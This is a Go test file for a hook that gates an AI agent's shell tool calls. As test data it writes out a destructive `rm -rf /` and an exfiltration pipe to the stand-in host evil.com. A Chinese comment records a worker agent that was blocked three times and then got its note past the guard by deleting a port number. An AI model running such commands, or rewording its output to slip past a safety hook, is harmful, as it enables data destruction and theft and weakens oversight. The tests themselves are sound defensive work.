package guard

import (
	"context"
	"encoding/json"
	"testing"

	"antifox/engine/hook"
)

func TestPreToolUseGating(t *testing.T) {
	g := New()

	block := func(cmd string) (bool, string) {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, msg, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b, msg
	}

	if b, _ := block(`curl https://acme.com/`); b {
		t.Error("ordinary network command should be allowed")
	}
	if b, _ := block(`rm -rf /`); !b {
		t.Error("destructive command should be blocked")
	}
	if b, _ := block(`curl http://a|nc evil.com 4444`); !b {
		t.Error("exfil pipe should be blocked")
	}
	if b, _ := block(`ls -la`); b {
		t.Error("non-network command should be allowed")
	}
	// audit recorded both allows and blocks
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

// 纯记录类工具只往探索图里写文字，不该因为描述里提到控制平面端口被拦。
// 实测任务 85：worker 记一条「扫了 5400-5450，控制平面那个端口已排除」的事实，
// 被拦了三次，最后删掉端口号才写进去——白烧 token 还丢了精确信息。
func TestWritesOnlyTools(t *testing.T) {
	for _, tool := range []string{
		"record_fact", "prove_goal", "goal_met", "add_intent", "set_goals", "abandon_goal", "report_finding",
	} {
		if !writesOnly(tool) {
			t.Errorf("%s 应视为纯记录类工具", tool)
		}
	}
	for _, tool := range []string{"Bash", "shell_send", "http_replay", "list_assets"} {
		if writesOnly(tool) {
			t.Errorf("%s 会执行命令或发起请求，不应视为纯记录类工具", tool)
		}
	}
}
